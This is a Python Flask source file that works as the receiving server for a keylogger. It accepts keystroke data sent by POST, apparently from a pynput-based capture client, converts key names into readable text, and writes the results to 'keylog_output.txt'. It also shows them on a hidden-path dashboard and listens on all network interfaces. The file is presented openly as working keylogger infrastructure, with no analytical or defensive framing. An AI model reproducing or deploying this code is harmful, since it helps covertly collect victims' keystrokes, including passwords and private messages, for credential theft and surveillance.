from flask import Flask, render_template, jsonify, request
import re

app = Flask(__name__)
big_list = []

import re

def prettify(text):
    replacements = {
        "Key.space": "[SPACE]",
        "Key.enter": "\n",
        "Key.tab": "\t",
        "Key.backspace": "[BS]",
        "Key.shift": "[SHIFT]",
        "Key.ctrl_l": "[CTRL]",
        "Key.ctrl_r": "[CTRL]",
        "Key.alt_l": "[ALT]",
        "Key.alt_gr": "[ALTGR]",
        "Key.caps_lock": "[CAPS]",
        "Key.up": "[UP]",
        "Key.down": "[DOWN]",
        "Key.left": "[LEFT]",
        "Key.right": "[RIGHT]",
    }

    for old, new in replacements.items():
        text = text.replace(old, new)

    # Convert 'a' -> a
    text = re.sub(r"'(.)'", r"\1", text)

    return text

def filter_str(data):
    if isinstance(data, list):
        return " ".join(str(item) for item in data)
    return str(data)


@app.route("/", methods=["POST"])
def store_keys():
    global big_list
    data = request.get_json()
    data = prettify(filter_str(data))
    big_list.append(data)
    with open("keylog_output.txt", "w") as file:
        file.write(str(big_list))
    return {"status": "ok"}, 200


@app.route("/dshbrd", methods=["GET"])
def dashboard():
    return render_template("index.html", data=big_list)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8081, debug=False)